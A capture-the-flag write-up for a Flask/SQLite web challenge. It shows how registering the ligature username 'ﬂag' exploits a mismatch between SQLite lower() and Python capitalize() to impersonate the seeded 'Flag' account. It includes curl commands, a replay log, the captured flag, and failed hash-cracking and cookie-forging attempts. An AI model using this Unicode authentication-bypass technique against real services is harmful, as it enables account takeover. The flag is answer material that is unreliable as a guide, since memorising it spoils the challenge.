# Mirror — FLAG_YARD / WEB

## Category
Web (Flask + SQLite, source provided)

## Summary
The auth system stores usernames via SQLite `lower()` but greets users via Python
`.capitalize()`. The seeded `flag` account's MD5 is deliberately uncrackable
("Believe me, this can't be cracked!"), and the session SECRET_KEY is randomized
at deploy, so both the password-crack and cookie-forge paths are dead ends.

The intended bug is a **Unicode case-fold mismatch between the two functions**:
Python treats the ligature `ﬂ` (U+FB02 LATIN SMALL LIGATURE FL) as titlecasing to
`Fl`, and SQLite's `lower()` does not touch non-ASCII at all. So registering the
username `ﬂag` (ligature + "ag"):
- `SQLite lower('ﬂag')` → `'ﬂag'` — no collision with the seeded `'flag'` row,
- `Python 'ﬂag'.capitalize()` → `'Flag'` exactly,
- the account page authorizes `session['user'] == 'Flag'` and serves `flag.txt`.

## Steps
1. `POST /sign_up` with `username=ﬂag` (U+FB02 + `ag`) and any password →
   `302 /login` ("User ﬂag created").
2. `POST /login` with the same username+password → `302 /account`,
   `session['user'] = 'Flag'`.
3. `GET /account` renders `Hi Flag, here is your secret: FlagY{...}`.

## Reproduce
```bash
B=http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com
curl -s -c cj -X POST "$B/sign_up" --data-urlencode 'username=ﬂag' --data-urlencode 'password=pass12345'
curl -s -b cj -c cj -X POST "$B/login"   --data-urlencode 'username=ﬂag' --data-urlencode 'password=pass12345'
curl -s -b cj "$B/account"
```
(Ligature = UTF-8 `EF AC 82` — `printf 'username=\xef\xac\x82ag&password=pass12345'`)

## Screenshots (`final/`)
- `1_signup_page.png` — sign-up form
- `2_signup_submitted.png` — post-registration flash, "User ﬂag created"
- `3_login_submitted.png` — after login, redirected to `/account`
- `4_account_flag.png` — "Hi Flag, here is your secret: FlagY{...}"

## Flag
`FlagY{a465936087fffb0eac1029fc61064d48}` — verified live twice (curl chain and
browser session, 2026-09-10).

## Dead ends (also explored)
- Crack `219c6a04e9e326e53e61e356694089c9`: rockyou + 35M seclists + masks/rules —
  no hit (it's a decoy).
- Forge Flask session cookie: deployed SECRET_KEY ≠ source default
  (`4cf129f6c1e7d7a7a96d944b78a935ac`) and not any obvious candidate
  (verified by trying to decode a real session cookie).
- All-ASCII case tricks fail: `lower()` collapses `FLAG`→`flag` (PK collision) and
  `.capitalize()` on registered rows can never equal `Flag` (stored strings are
  all-lowercase ASCII, and no exotic char uppercases to ASCII `F`).

## Re-verification — 2026-09-16 (fresh run, `solve_mirror_local.py`)

Re-walked the whole chain against the live instance rather than trusting the 2026-09-10 record:

```
sign_up 'flag'  -> 200 "Username is already registered"     \
sign_up 'FLAG'  -> 200 "Username is already registered"      > SQLite lower() folds every ASCII
sign_up 'Flag'  -> 200 "Username is already registered"     /  spelling onto the seeded row
sign_up 'ﬂag'   -> 200 "User ﬂag created"                   <- U+FB02 passes lower() untouched
POST /login 'ﬂag' + correct pw -> 302 /account
session cookie payload (unsigned decode) -> b'{"user":"Flag"}'
GET /account -> "Hi Flag, here is your secret: FlagY{a465936087fffb0eac1029fc61064d48} ."
```

Controls: no session → `302 /login`; ligature + **wrong** password → `302 /login`; unregistered
ASCII lookalike → `302 /login`. Flag identical to the 2026-09-10 read.

**Re-run pitfall:** the seeded `flag` row is recreated when the app *process* starts
(`drop table`/`create` at import), but a lookalike row registered earlier in the same process
lifetime survives — so a second `sign_up` answers "already registered" and the **original**
password must be reused (the solver now tries a small fallback list).
